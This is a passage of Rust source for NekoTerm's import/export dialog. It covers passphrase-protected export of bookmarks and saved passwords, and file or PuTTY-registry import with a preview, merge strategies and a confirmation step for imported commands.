        subs.push(cx.subscribe_in(
            &import_path,
            window,
            |this, _f, ev: &FieldEvent, window, cx| match ev {
                FieldEvent::Changed => {
                    match path_edit_action(&this.state, this.import_source, false) {
                        PathEditAction::Ignore => return,
                        PathEditAction::InvalidatePreview => {
                            this.detected = None;
                            this.options_changed(cx);
                            return;
                        }
                        PathEditAction::Changed | PathEditAction::Submit { .. } => {}
                    }
                    this.import_source = ImportSource::File;
                    this.detected = None;
                    this.options_changed(cx);
                    // Look into the file once typing pauses, so the passphrase field is there (when the file
                    // holds saved passwords) before the first preview, not only after it has complained.
                    this.schedule_inspect(window, cx);
                }
                FieldEvent::Submit => {
                    match path_edit_action(&this.state, this.import_source, true) {
                        PathEditAction::Ignore | PathEditAction::InvalidatePreview => return,
                        PathEditAction::Submit { reset_source } => {
                            if reset_source {
                                this.import_source = ImportSource::File;
                                this.detected = None;
                                this.options_changed(cx);
                            }
                        }
                        PathEditAction::Changed => {}
                    }
                    this.inspect(window, cx, false);
                }
                FieldEvent::Cancel => this.request_close(cx),
            },
        ));
        subs.push(cx.subscribe_in(
            &import_pass,
            window,
            |this, _f, ev: &FieldEvent, window, cx| match ev {
                FieldEvent::Changed => {
                    if matches!(this.state, ImportState::Importing) {
                        return;
                    }
                    this.options_changed(cx);
                }
                FieldEvent::Submit => this.start_preview(window, cx),
                FieldEvent::Cancel => this.request_close(cx),
            },
        ));
        let d = ImportExportDialog {
            tab: start.tab(),
            export_path,
            export_pass,
            export_pass2,
            export_secrets: false,
            export_state: ExportState::Idle,
            import_path,
            import_pass,
            import_source: ImportSource::File,
            #[cfg(windows)]
            has_putty_registry: nekoterm_store::importers::has_live_putty_sessions(),
            strategy: MergeStrategy::Skip,
            include_settings: true,
            include_passwords: true,
            detected: None,
            preview_input: None,
            confirmed: false,
            state: ImportState::Idle,
            options_gen: 0,
            preview_gen: 0,
            error: None,
            changes_list: UniformListScrollHandle::new(),
            warn_scroll: ScrollHandle::new(),
            key_notes: Vec::new(),
            body_scroll: ScrollHandle::new(),
            focus: cx.focus_handle(),
            inspect_gen: 0,
            _inspect_task: None,
            heading_bounds: Default::default(),
            scroll_to_heading: Default::default(),
            export_fields_enabled: true,
            import_fields_enabled: true,
            _subs: subs,
        };
        d.focus_path_field(window, cx);
        d
    }

    /// The file field of the tab that is showing takes the keyboard.
    fn focus_path_field(&self, window: &mut Window, cx: &mut Context<Self>) {
        let field = match self.tab {
            Tab::Export => &self.export_path,
            Tab::Import => &self.import_path,
        };
        field.update(cx, |f, _| f.focus(window));
    }

    /// Any option changed: the preview (and the bytes it ran with, and the confirmation) is void.
    fn options_changed(&mut self, cx: &mut Context<Self>) {
        self.options_gen = self.options_gen.wrapping_add(1);
        let busy = self.state.busy();
        self.state = transition(
            std::mem::replace(&mut self.state, ImportState::Idle),
            ImportEvent::OptionsChanged,
        );
        if !busy {
            self.preview_input = None;
            self.confirmed = false;
        }
        self.error = None;
        cx.notify();
    }

    fn send(&mut self, e: ImportEvent) {
        self.state = transition(std::mem::replace(&mut self.state, ImportState::Idle), e);
    }

    fn open_unlock(&mut self, cx: &mut Context<Self>) {
        cx.emit(AppRequest::Open(DialogKind::Unlock {
            reason: "Saved passwords are needed for this operation.".into(),
        }));
    }

    /// Called by the root after the unlock dialog succeeded: clear the "locked" error.
    pub fn vault_unlocked(&mut self, cx: &mut Context<Self>) {
        self.error = None;
        if matches!(
            self.export_state,
            ExportState::Failed(OpError { locked: true, .. })
        ) {
            self.export_state = ExportState::Idle;
        }
        if matches!(self.state, ImportState::Failed(_)) {
            self.state = ImportState::Idle;
        }
        cx.notify();
    }

    /// Called by the root when the vault locks: clear passphrases and drop any active preview.
    pub fn vault_locked(&mut self, cx: &mut Context<Self>) {
        self.options_gen = self.options_gen.wrapping_add(1);
        self.preview_gen = self.preview_gen.wrapping_add(1);
        self.inspect_gen = self.inspect_gen.wrapping_add(1);
        self._inspect_task = None;
        for f in [&self.export_pass, &self.export_pass2, &self.import_pass] {
            f.update(cx, |f, cx| drop(Zeroizing::new(f.take_text(cx))));
        }
        self.preview_input = None;
        self.confirmed = false;
        if matches!(
            self.state,
            ImportState::Previewed(_) | ImportState::Previewing
        ) {
            self.state = ImportState::Idle;
            self.key_notes.clear();
            self.error = None;
        }
        cx.notify();
    }

    // -------------------------------------------------------------- export

    fn start_export(&mut self, overwrite: bool, window: &mut Window, cx: &mut Context<Self>) {
        if matches!(self.export_state, ExportState::Working) {
            return;
        }
        let path = self.export_path.read(cx).text().trim().to_string();
        if path.is_empty() {
            self.export_state =
                ExportState::Failed(OpError::plain("Choose where to save the export."));
            cx.notify();
            return;
        }
        let pass = if self.export_secrets {
            let p = Zeroizing::new(self.export_pass.read(cx).text().to_string());
            let p2 = Zeroizing::new(self.export_pass2.read(cx).text().to_string());
            if p.chars().count() < 8 {
                self.export_state = ExportState::Failed(OpError::plain(
                    "The passphrase needs at least 8 characters.",
                ));
                cx.notify();
                return;
            }
            if *p != *p2 {
                self.export_state =
                    ExportState::Failed(OpError::plain("The two passphrase entries do not match."));
                cx.notify();
                return;
            }
            Some(p)
        } else {
            None
        };
        let Some(svc) = services(cx) else {
            self.export_state = ExportState::Failed(OpError::plain("The data store is not open."));
            cx.notify();
            return;
        };
        self.export_state = ExportState::Working;
        let p = PathBuf::from(path);
        let shown = p.display().to_string();
        crate::app::bg_in(
            window,
            cx,
            move || {
                let r = run_export_report(&svc, &p, pass.as_ref().map(|s| s.as_str()), overwrite);
                crate::alloc_tuning::trim();
                r
            },
            move |this, r, _w, cx| {
                this.export_state = match r {
                    Ok((n, 0)) => ExportState::Done(format!("Exported {n} bookmark(s) to {shown}")),
                    Ok((n, left_out)) => ExportState::Done(format!(
                        "Exported {n} bookmark(s) to {shown}. {left_out} saved password(s) were left out: they cannot be used for the address their bookmark has now. Enter them again in the bookmark and export again to include them."
                    )),
                    Err(e) => ExportState::Failed(e),
                };
                if matches!(this.export_state, ExportState::Done(_)) {
                    this.export_pass
                        .update(cx, |f, cx| drop(Zeroizing::new(f.take_text(cx))));
                    this.export_pass2
                        .update(cx, |f, cx| drop(Zeroizing::new(f.take_text(cx))));
                }
                cx.notify();
            },
        );
        cx.notify();
    }

    // -------------------------------------------------------------- import

    fn browse(&mut self, window: &mut Window, cx: &mut Context<Self>) {
        if self.state.busy() {
            return;
        }
        let rx = cx.prompt_for_paths(PathPromptOptions {
            files: true,
            directories: false,
            multiple: false,
            prompt: Some("Import (.json, .reg, .mxtsessions, .yaml, .yml)".into()),
        });
        cx.spawn_in(window, async move |this, cx| {
            // A missing portal or a cancelled dialog leaves the path field as it was.
            if let Ok(Ok(Some(paths))) = rx.await
                && let Some(p) = paths.into_iter().next()
            {
                let _ = this.update_in(cx, |d, window, cx| {
                    if d.state.busy() {
                        return;
                    }
                    let s = p.to_string_lossy().to_string();
                    d.import_source = ImportSource::File;
                    d.import_path.update(cx, |f, cx| f.set_text(&s, cx));
                    d.detected = None;
                    d.options_changed(cx);
                    d.inspect(window, cx, false);
                });
            }
        })
        .detach();
    }

    #[cfg(windows)]
    fn start_putty_registry_preview(&mut self, window: &mut Window, cx: &mut Context<Self>) {
        if self.state.busy() || !self.has_putty_registry {
            return;
        }
        self._inspect_task = None;
        self.inspect_gen = self.inspect_gen.wrapping_add(1);
        self.import_source = ImportSource::PuttyRegistry;
        self.detected = Some(Detected::Competitor(CompetitorFormat::PuttyRegistry));
        self.options_changed(cx);
        self.start_preview(window, cx);
    }

    /// Look into the file named in the path field a moment after the last edit.
    fn schedule_inspect(&mut self, window: &mut Window, cx: &mut Context<Self>) {
        self.inspect_gen = self.inspect_gen.wrapping_add(1);
        let g = self.inspect_gen;
        self._inspect_task = Some(cx.spawn_in(window, async move |this, cx| {
            cx.background_executor()
                .timer(std::time::Duration::from_millis(350))
                .await;
            let _ = this.update_in(cx, |d, window, cx| {
                if d.inspect_gen == g {
                    d.inspect(window, cx, true);
                }
            });
        }));
    }

    /// `quiet`: the path may be half typed, so a file that cannot be read says nothing yet.
    fn inspect(&mut self, window: &mut Window, cx: &mut Context<Self>, quiet: bool) {
        self._inspect_task = None;
        self.inspect_gen = self.inspect_gen.wrapping_add(1);
        if self.state.busy() {
            return;
        }
        let ran_for = self.inspect_gen;
        let path = PathBuf::from(self.import_path.read(cx).text().trim());
        if path.as_os_str().is_empty() {
            return;
        }
        crate::app::bg_in(
            window,
            cx,
            move || run_inspect(&path),
            move |this, r, _w, cx| {
                // The path was edited or another inspect/preview/import started while the file
                // was being read: drop this stale answer unconditionally.
                if this.inspect_gen != ran_for || !matches!(this.state, ImportState::Idle) {
                    return;
                }
                match r {
                    Ok(d) => {
                        this.detected = Some(d);
                        this.error = None;
                    }
                    Err(_) if quiet => this.detected = None,
                    Err(e) => this.error = Some(e),
                }
                cx.notify();
            },
        );
    }

    fn needs_passphrase(&self) -> bool {
        self.include_passwords
            && matches!(
                self.detected,
                Some(Detected::NekoTerm { has_secrets: true })
            )
    }

    fn request(&self, cx: &gpui::App) -> ImportRequest {
        ImportRequest {
            path: PathBuf::from(self.import_path.read(cx).text().trim()),
            strategy: self.strategy,
            include_settings: self.include_settings,
            include_passwords: self.include_passwords,
            passphrase: Zeroizing::new(self.import_pass.read(cx).text().to_string()),
        }
    }

    fn start_preview(&mut self, window: &mut Window, cx: &mut Context<Self>) {
        if self.state.busy() {
            return;
        }
        self._inspect_task = None;
        self.inspect_gen = self.inspect_gen.wrapping_add(1);
        let source = self.import_source;
        if source == ImportSource::File {
            if self.import_path.read(cx).text().trim().is_empty() {
                self.error = Some(OpError::plain("Choose the file to import."));
                cx.notify();
                return;
            }
            if self.needs_passphrase() && self.import_pass.read(cx).text().is_empty() {
                self.error = Some(OpError::plain(
                    "This file contains saved passwords: enter the passphrase it was exported with, or untick \"Import saved passwords\".",
                ));
                cx.notify();
                return;
            }
        }
        let Some(svc) = services(cx) else {
            self.error = Some(OpError::plain("The data store is not open."));
            cx.notify();
            return;
        };
        self.error = None;
        self.confirmed = false;
        self.preview_input = None;
        self.preview_gen = self.preview_gen.wrapping_add(1);
        let preview_gen = self.preview_gen;
        self.send(ImportEvent::PreviewStarted);
        let req = self.request(cx);
        let strategy = self.strategy;
        let ran_with = self.options_gen;
        crate::app::bg_in(
            window,
            cx,
            move || {
                let r = (|| {
                    let input = match source {
                        ImportSource::File => load_import(&req)?,
                        ImportSource::PuttyRegistry => load_putty_registry_import(strategy)?,
                    };
                    let report = run_import(&svc, &input, true, None)?;
                    Ok::<_, OpError>((Arc::new(input), report))
                })();
                crate::alloc_tuning::trim();
                r
            },
            move |this, r, _w, cx| {
                this.finish_preview(preview_gen, ran_with, r, cx);
            },
        );
        cx.notify();
    }

    fn finish_preview(
        &mut self,
        preview_gen: u64,
        ran_with: u64,
        r: Result<(Arc<ImportInput>, ImportReport), OpError>,
        cx: &mut Context<Self>,
    ) {
        // Stale preview from before a vault lock or a newer preview: silently drop so it cannot
        // cancel, wipe, or stamp an error onto the current state.
        if self.preview_gen != preview_gen {
            return;
        }
        // An option changed while the file was being checked: this result is for options that
        // are no longer shown. Throw it away rather than show it, or apply it, under the new ones.
        if self.options_gen != ran_with {
            self.send(ImportEvent::Discard);
            self.preview_input = None;
            self.error = Some(OpError::plain(
                "An option changed while the file was being checked, so that result was discarded. Check the file again.",
            ));
            cx.notify();
            return;
        }
        match r {
            Ok((input, report)) => {
                self.detected = Some(input.detected.clone());
                self.preview_input = Some(input);
                self.key_notes = report
                    .keybindings_after
                    .as_ref()
                    .map(keybinding_notes)
                    .unwrap_or_default();
                self.send(ImportEvent::PreviewOk(Box::new(report)));
                // Bring the heading of the result into view, no further: the box opens where it was.
                self.scroll_to_heading.set(true);
            }
            Err(e) => {
                self.send(ImportEvent::Failed(e.text.clone()));
                self.error = Some(e);
            }
        }
        cx.notify();
    }

    fn start_import(&mut self, window: &mut Window, cx: &mut Context<Self>) {
        if !self.state.may_apply(self.confirmed) {
            return;
        }
        self._inspect_task = None;
        self.inspect_gen = self.inspect_gen.wrapping_add(1);
        let (ImportState::Previewed(expected), Some(input)) =
            (&self.state, self.preview_input.clone())
        else {
            return;
        };
        let expected = expected.clone();
        let Some(svc) = services(cx) else { return };
        self.error = None;
        self.send(ImportEvent::ImportStarted);
        crate::app::bg_in(
            window,
            cx,
            move || {
                let r = (|| {
                    let before = svc.store().settings().ok();
                    let mut r = run_import(&svc, &input, false, Some(&expected))?;
                    // Both settings fix-ups in one write; a failed write is told in the result.
                    let fixed = svc
                        .store()
                        .update_settings(|st| import_fixups(before.as_ref(), st));
                    if let Some(w) = fixup_warning(&fixed) {
                        r.warnings.push(w);
                    }
                    Ok::<_, OpError>(r)
                })();
                crate::alloc_tuning::trim();
                r
            },
            |this, r, _w, cx| {
                match r {
                    Ok(report) => {
                        cx.emit(AppRequest::BookmarksChanged);
                        cx.emit(AppRequest::LayoutsChanged);
                        cx.emit(AppRequest::ThemesChanged);
                        cx.emit(AppRequest::Toast(ToastLevel::Success, toast_text(&report)));
                        this.import_pass
                            .update(cx, |f, cx| drop(Zeroizing::new(f.take_text(cx))));
                        this.preview_input = None;
                        this.confirmed = false;
                        this.send(ImportEvent::ImportOk(Box::new(report)));
                    }
                    Err(e) => {
                        this.send(ImportEvent::Failed(e.text.clone()));
                        this.error = Some(e);
                    }
                }
                cx.notify();
            },
        );
        cx.notify();
    }

    fn report_of(&self) -> Option<(&ImportReport, bool)> {
        match &self.state {
            ImportState::Previewed(r) => Some((r, false)),
            ImportState::Done(r) => Some((r, true)),
            _ => None,
        }
    }

    fn change_rows(
        &mut self,
        range: std::ops::Range<usize>,
        cx: &mut Context<Self>,
    ) -> Vec<AnyElement> {
        let p = palette::current(cx);
        let Some((report, _)) = self.report_of() else {
            return Vec::new();
        };
        range
            .filter_map(|i| report.changes.get(i))
            .map(|c| {
                let color = match c.action {
                    Action::Created => p.ok,
                    Action::Updated | Action::Duplicated => p.accent_fg,
                    Action::Skipped => p.text_dim,
                    Action::Invalid => p.danger,
                };
                let (kind, name) = if c.kind == "keybinding" {
                    (
                        "keybinding",
                        crate::ui::display::display_text(&keybinding_line(&c.id, &c.name), 160),
                    )
                } else {
                    (c.kind, crate::ui::display::display_text(&c.name, 160))
                };
                div()
                    .h(px(ROW_H))
                    .px(px(6.0))
                    .flex()
                    .items_center()
                    .gap(px(8.0))
                    .child(
                        div()
                            .w(px(58.0))
                            .text_size(px(11.0))
                            .text_color(hsla(color))
                            .child(action_label(c.action)),
                    )
                    .child(
                        div()
                            .w(px(100.0))
                            .text_size(px(11.0))
                            .text_color(hsla(p.text_dim))
                            .child(kind),
                    )
                    .child(div().flex_1().min_w(px(0.0)).truncate().child(name))
                    .into_any_element()
            })
            .collect()
    }

    fn is_busy(&self) -> bool {
        self.state.busy() || matches!(self.export_state, ExportState::Working)
    }

    fn request_close(&self, cx: &mut Context<Self>) {
        if !self.is_busy() {
            cx.emit(AppRequest::CloseDialog);
        }
    }

    fn on_key(&mut self, ev: &KeyDownEvent, window: &mut Window, cx: &mut Context<Self>) {
        if dialog_key(ev, window, cx) == Some(ModalKey::Cancel) {
            self.request_close(cx);
            cx.stop_propagation();
        }
    }

    // ---------------------------------------------------------- drawing

    fn error_line(&self, e: &OpError, p: &Palette, cx: &mut Context<Self>) -> AnyElement {
        let mut row = div()
            .flex()
            .flex_col()
            .gap(px(4.0))
            .child(message(e.text.clone(), p.danger));
        if e.locked {
            row = row.child(div().flex().child(button(
                "err-unlock",
                "Unlock...",
                ButtonKind::Secondary,
                true,
                p,
                cx.listener(|this, _e, _w, cx| this.open_unlock(cx)),
            )));
        }
        row.into_any_element()
    }

    fn export_tab(&mut self, p: &Palette, cx: &mut Context<Self>) -> AnyElement {
        let working = matches!(self.export_state, ExportState::Working);
        let mut col = div().flex().flex_col().w_full().gap(px(8.0));
        col = col
            .child(div().text_color(hsla(p.text_dim)).child("Writes your groups, bookmarks, your own themes and your portable settings to one JSON file. Saved passwords are left out unless you tick the box below."))
            .child(div().child("File").text_size(px(12.0)))
            .child(div().w(px(560.0)).child(self.export_path.clone()))
            .child(checkbox("export-secrets", "Include saved passwords (encrypted with a passphrase)", self.export_secrets, !working, p, cx.listener(|this, _e, _w, cx| {
                this.export_secrets = !this.export_secrets;
                this.export_state = ExportState::Idle;
                cx.notify();
            })));
        if self.export_secrets {
            col = col
                .child(div().w(px(560.0)).child(self.export_pass.clone()))
                .child(div().w(px(560.0)).child(self.export_pass2.clone()))
                .child(message("The passphrase protects the passwords inside the file. Anyone with the file and the passphrase can read them; there is no recovery if you forget it. The password vault must be unlocked.", p.warn));
        }
        match &self.export_state {
            ExportState::Idle => {}
            ExportState::Working => {
                col = col.child(div().text_color(hsla(p.accent_fg)).child("Exporting..."))
            }
            ExportState::Done(t) => col = col.child(message(t.clone(), p.ok)),
            ExportState::Failed(e) => {
                let e = e.clone();
                col = col.child(self.error_line(&e, p, cx));
                if e.exists {
                    col = col.child(div().flex().child(button(
                        "do-overwrite",
                        "Replace it",
                        ButtonKind::Danger,
                        !working,
                        p,
                        cx.listener(|this, _e, window, cx| this.start_export(true, window, cx)),
                    )));
                }
            }
        }
        col = col.child(div().flex().child(button(
            "do-export",
            "Export",
            ButtonKind::Primary,
            !working,
            p,
            cx.listener(|this, _e, window, cx| this.start_export(false, window, cx)),
        )));
        col.into_any_element()
    }

    fn import_tab(&mut self, p: &Palette, cx: &mut Context<Self>) -> AnyElement {
        let busy = self.state.busy();
        let strat_seg = |s: MergeStrategy, cx: &mut Context<Self>| {
            segment(
                strategy_label(s),
                strategy_label(s),
                self.strategy == s,
                p,
                cx.listener(move |this, _e, _w, cx| {
                    // While a preview or an import runs the options are frozen (the result would be
                    // shown, and applied, under options the user did not see it run with).
                    if this.state.busy() {
                        return;
                    }
                    this.strategy = s;
                    this.options_changed(cx);
                }),
            )
        };
        let mut col = div().flex().flex_col().w_full().gap(px(8.0));
        #[cfg_attr(not(windows), allow(unused_mut))]
        let mut source_row = div()
            .flex()
            .flex_wrap()
            .items_center()
            .gap(px(8.0))
            .child(
                div()
                    .flex_1()
                    .min_w(px(300.0))
                    .child(self.import_path.clone()),
            )
            .child(button(
                "browse",
                "Browse...",
                ButtonKind::Secondary,
                !busy,
                p,
                cx.listener(|this, _e, window, cx| this.browse(window, cx)),
            ));
        #[cfg(windows)]
        {
            source_row = source_row.child(button(
                "from-putty-reg",
                "From PuTTY Registry",
                ButtonKind::Secondary,
                !busy && self.has_putty_registry,
                p,
                cx.listener(|this, _e, window, cx| this.start_putty_registry_preview(window, cx)),
            ));
        }
        col = col
            .child(div().child("File").text_size(px(12.0)))
            .child(source_row);
        #[cfg(windows)]
        if !self.has_putty_registry {
            col = col.child(
                div()
                    .text_size(px(11.0))
                    .text_color(hsla(p.text_dim))
                    .child("No saved PuTTY sessions were found in the Windows Registry."),
            );
        }
        if let Some(d) = &self.detected {
            col = col.child(
                div()
                    .text_size(px(12.0))
                    .text_color(hsla(p.text_dim))
                    .child(format!(
                        "Detected: {}",
                        crate::ui::display::display_text(&d.describe(), 160)
                    )),
            );
        }
        let is_competitor = self.detected.as_ref().is_some_and(Detected::is_competitor)
            || self.import_source == ImportSource::PuttyRegistry;
        col = col
            .child(
                div()
                    .flex()
                    .items_center()
                    .gap(px(8.0))
                    .child("When it already exists")
                    .child(segmented_fit(
                        "strategy",
                        p,
                        vec![
                            strat_seg(MergeStrategy::Skip, cx),
                            strat_seg(MergeStrategy::Overwrite, cx),
                            strat_seg(MergeStrategy::Duplicate, cx),
                        ],
                    )),
            )
            .child(
                div()
                    .text_size(px(12.0))
                    .text_color(hsla(p.text_dim))
                    .child(strategy_explain(self.strategy)),
            );
        if is_competitor {
            col = col.child(
                div()
                    .text_size(px(12.0))
                    .text_color(hsla(p.text_dim))
                    .child("Passwords and app settings are never imported from third-party exports. Enter any saved passwords again in NekoTerm after importing."),
            );
        } else {
            col = col
                .child(checkbox(
                    "inc-settings",
                    "Import portable settings (appearance, scrollback, keybindings, history)",
                    self.include_settings,
                    !busy,
                    p,
                    cx.listener(|this, _e, _w, cx| {
                        this.include_settings = !this.include_settings;
                        this.options_changed(cx);
                    }),
                ))
                .child(checkbox(
                    "inc-pw",
                    "Import saved passwords (needs the password vault unlocked)",
                    self.include_passwords,
                    !busy,
                    p,
                    cx.listener(|this, _e, _w, cx| {
                        this.include_passwords = !this.include_passwords;
                        this.options_changed(cx);
                    }),
                ));
            if self.needs_passphrase() {
                col = col
                    .child(div().text_size(px(12.0)).child(
                        "This file holds saved passwords: enter the passphrase it was exported with",
                    ))
                    .child(div().w(px(560.0)).child(self.import_pass.clone()));
            }
        }
        if let Some(e) = self.error.clone() {
            col = col.child(self.error_line(&e, p, cx));
        }
        match &self.state {
            ImportState::Previewing => {
                col = col.child(
                    div()
                        .text_color(hsla(p.accent_fg))
                        .child("Checking the file (nothing is changed)..."),
                )
            }
            ImportState::Importing => {
                col = col.child(div().text_color(hsla(p.accent_fg)).child("Importing..."))
            }
            _ => {}
        }
        if self.state.can_import() && !self.state.may_apply(self.confirmed) {
            col = col.child(message("This file adds commands or moves bookmarks. Review them below and tick the box before importing.", p.danger));
        }
        if let Some((report, done)) = self.report_of() {
            let report = report.clone();
            let (hb, want, scroll) = (
                self.heading_bounds.clone(),
                self.scroll_to_heading.clone(),
                self.body_scroll.clone(),
            );
            col = col.child(
                gpui::canvas(
                    move |bounds, window, _cx| {
                        hb.set(Some(bounds));
                        if want.replace(false) {
                            // Show the heading and the first lines under it (about 90 px), scrolling as little as possible.
                            let mut b = bounds;
                            b.size.height = px(90.0);
                            crate::ui::scroll::ensure_visible(&scroll, b);
                            crate::ui::scroll::redraw_after_this_frame(window);
                        }
                    },
                    |_, _, _, _| {},
                )
                .w_full()
                .h(px(0.0)),
            );
            col = col.child(
                div()
                    .pt(px(6.0))
                    .text_color(hsla(p.accent_fg))
                    .child(if done {
                        "Imported"
                    } else {
                        "Preview: this is what importing would do"
                    }),
            );
            for line in summarize(&report) {
                col = col.child(div().text_size(px(12.0)).child(line));
            }
            let lines = confirmation_lines(&report);
            if !lines.is_empty() && !done {
                let mut w = div()
                    .flex_shrink_0()
                    .p(px(8.0))
                    .border_1()
                    .border_color(hsla(p.danger))
                    .rounded(px(4.0))
                    .flex()
                    .flex_col()
                    .gap(px(3.0));
                w =
                    w.child(div().text_color(hsla(p.danger)).child(
                        "Review before importing: this file adds commands or moves bookmarks",
                    ));
                for t in lines.iter().take(50) {
                    w = w.child(div().text_size(px(12.0)).child(format!("\u{2022} {t}")));
                }
                if lines.len() > 50 {
                    w = w.child(
                        div()
                            .text_size(px(12.0))
                            .text_color(hsla(p.text_dim))
                            .child(format!("... and {} more", lines.len() - 50)),
                    );
                }
                if !report.secrets_dropped.is_empty() {
                    w = w.child(
                        div()
                            .text_size(px(12.0))
                            .text_color(hsla(p.text_dim))
                            .child(format!(
                                "{} saved password(s) for the old places will be removed.",
                                report.secrets_dropped.len()
                            )),
                    );
                }
                w = w.child(checkbox(
                    "confirm-risky",
                    "I have read this and want to import it",
                    self.confirmed,
                    !busy,
                    p,
                    cx.listener(|this, _e, _w, cx| {
                        this.confirmed = !this.confirmed;
                        cx.notify();
                    }),
                ));
                col = col.child(w);
            }
            let same = same_target_lines(&report);
            if !same.is_empty() && !done {
                let mut w =
                    div()
                        .flex_shrink_0()
                        .p(px(8.0))
                        .border_1()
                        .border_color(hsla(p.warn))
                        .rounded(px(4.0))
                        .flex()
                        .flex_col()
                        .gap(px(3.0))
                        .child(div().text_color(hsla(p.warn)).child(
                            "Already saved: importing adds a second bookmark for these places",
                        ));
                for t in same.iter().take(50) {
                    w = w.child(div().text_size(px(12.0)).child(format!("\u{2022} {t}")));
                }
                if same.len() > 50 {
                    w = w.child(
                        div()
                            .text_size(px(12.0))
                            .text_color(hsla(p.text_dim))
                            .child(format!("... and {} more", same.len() - 50)),
                    );
                }
                col = col.child(w);
            }
            if !self.key_notes.is_empty() {
                let mut lines = div().flex().flex_col().gap(px(3.0));
                for t in &self.key_notes {
                    lines = lines.child(div().text_size(px(12.0)).child(format!("\u{2022} {t}")));
                }
                col = col.child(
                    div()
                        .flex_shrink_0()
                        .p(px(8.0))
                        .border_1()
                        .border_color(hsla(p.warn))
                        .rounded(px(4.0))
                        .flex()
                        .flex_col()
                        .gap(px(3.0))
                        .child(
                            div()
                                .text_color(hsla(p.warn))
                                .child("Keyboard shortcuts after this import"),
                        )
                        .child(lines),
                );
            }
            if !report.warnings.is_empty() {
                // The padding and the heading belong to the box; only the lines scroll. (Padding on the
                // scrolling element itself is lost at the top when it scrolls, which clipped the heading.)
                let mut lines = scroll_container("warnings", &self.warn_scroll, p)
                    .max_h(px(110.0))
                    .flex()
                    .flex_col()
                    .gap(px(3.0));
                for t in report.warnings.iter().take(200) {
                    lines = lines.child(div().text_size(px(12.0)).child(format!(
                        "\u{2022} {}",
                        crate::ui::display::display_text(t, 240)
                    )));
                }
                if report.warnings.len() > 200 {
                    lines = lines.child(
                        div()
                            .text_size(px(12.0))
                            .text_color(hsla(p.text_dim))
                            .child(format!("... and {} more", report.warnings.len() - 200)),
                    );
                }
                col = col.child(
                    div()
                        .flex_shrink_0()
                        .p(px(8.0))
                        .border_1()
                        .border_color(hsla(p.warn))
                        .rounded(px(4.0))
                        .flex()
                        .flex_col()
                        .gap(px(3.0))
                        .child(
                            div()
                                .text_color(hsla(p.warn))
                                .child(format!("{} warning(s)", report.warnings.len())),
                        )
                        .child(lines),
                );
            }
            if !report.changes.is_empty() {
                let this = cx.entity();
                let n = report.changes.len();
                let rows_h = (n as f32 * ROW_H).min(130.0);
                col = col.child(
                    div()
                        .flex_shrink_0()
                        .h(px(rows_h))
                        .border_1()
                        .border_color(hsla(p.border))
                        .rounded(px(4.0))
                        .child(virtual_list(
                            "import-changes",
                            n,
                            &self.changes_list,
                            p,
                            move |range, _w, cx| this.update(cx, |d, cx| d.change_rows(range, cx)),
                        )),
                );
            }
        }
        col.into_any_element()
    }
}

impl Render for ImportExportDialog {
    fn render(&mut self, window: &mut Window, cx: &mut Context<Self>) -> impl IntoElement {
        let p = palette::current(cx);
        // Use the room the window has: the preview is what the user came for, so it should not sit
        // below a fold of a fixed 300 px box (the dialog may use 92% of the window; its chrome is about 190 px).
        let body_h = (f32::from(window.viewport_size().height) * 0.92 - 190.0).max(300.0);
        let export_enabled = !matches!(self.export_state, ExportState::Working);
        let import_enabled = !self.state.busy();
        let update_export_enabled = self.export_fields_enabled != export_enabled;
        let update_import_enabled = self.import_fields_enabled != import_enabled;
        for f in [&self.export_path, &self.export_pass, &self.export_pass2] {
            f.update(cx, |f, cx| {
                f.set_palette(p);
                if update_export_enabled {
                    f.set_enabled(export_enabled, cx);
                }
            });
        }
        self.export_fields_enabled = export_enabled;
        for f in [&self.import_path, &self.import_pass] {
            f.update(cx, |f, cx| {
                f.set_palette(p);
                if update_import_enabled {
                    f.set_enabled(import_enabled, cx);
                }
            });
        }
        self.import_fields_enabled = import_enabled;
        let tabs = segmented(
            "ie-tabs",
            &p,
            vec![
                segment(
                    "tab-export",
                    "Export",
                    self.tab == Tab::Export,
                    &p,
                    cx.listener(|this, _e, w, cx| {
                        this.tab = Tab::Export;
                        this.focus_path_field(w, cx);
                        cx.notify();
                    }),
                ),
                segment(
                    "tab-import",
                    "Import",
                    self.tab == Tab::Import,
                    &p,
                    cx.listener(|this, _e, w, cx| {
                        this.tab = Tab::Import;
                        this.focus_path_field(w, cx);
                        cx.notify();
                    }),
                ),
            ],
        );
        let content = match self.tab {
            Tab::Export => self.export_tab(&p, cx),
            Tab::Import => self.import_tab(&p, cx),
        };
        let body = div()
            .flex()
            .flex_col()
            .gap(px(10.0))
            .child(
                div()
                    .flex()
                    .flex_row()
                    .flex_wrap()
                    .items_center()
                    .justify_between()
                    .gap(px(8.0))
                    .child(tabs)
                    .child(button(
                        "import-ssh-config",
                        "Import from ~/.ssh/config...",
                        ButtonKind::Secondary,
                        !self.is_busy(),
                        &p,
                        cx.listener(|this, _e, _w, cx| {
                            if !this.is_busy() {
                                cx.emit(AppRequest::Open(DialogKind::SshConfigImport {
                                    preselect: None,
                                }))
                            }
                        }),
                    )),
            )
            .child({
                // The Import tab has a fixed height so that the buttons in the footer, which belong to it,
                // stay where they are while a preview appears; Export is short and takes what it needs.
                // Room on the right for the scrollbar thumb: full-width rows (checkboxes, lists) must not be drawn over it.
                let sc = scroll_container("ie-scroll", &self.body_scroll, &p)
                    .w_full()
                    .pr(px(12.0));
                if self.tab == Tab::Import {
                    sc.h(px(body_h))
                } else {
                    sc.max_h(px(body_h))
                }
                .child(content)
            })
            .into_any_element();
        // Preview and Import live in the footer on the Import tab: they stay in reach whatever the preview
        // below scrolled to (the confirmation box is at the bottom of the body, the buttons are not).
        let mut footer = dialog_footer();
        if self.tab == Tab::Import {
            let busy = self.state.busy();
            footer = footer
                .child(button(
                    "preview",
                    "Preview",
                    if self.state.can_import() {
                        ButtonKind::Secondary
                    } else {
                        ButtonKind::Primary
                    },
                    !busy,
                    &p,
                    cx.listener(|this, _e, window, cx| this.start_preview(window, cx)),
                ))
                .child(button(
                    "do-import",
                    "Import",
                    ButtonKind::Primary,
                    self.state.may_apply(self.confirmed),
                    &p,
                    cx.listener(|this, _e, window, cx| this.start_import(window, cx)),
                ));
        }
        let footer = footer
            .child(button(
                "close",
                "Close",
                ButtonKind::Secondary,
                !self.is_busy(),
                &p,
                cx.listener(|this, _e, _w, cx| this.request_close(cx)),
            ))
            .into_any_element();
        dialog_root(
            "import-export-dialog",
            &self.focus,
            cx.listener(Self::on_key),
        )
        .child(modal_frame(
            &p,
            window,
            "Import / export",
            740.0,
            body,
            Some(footer),
        ))
    }
}

#[cfg(test)]
mod tests {
    use super::*;
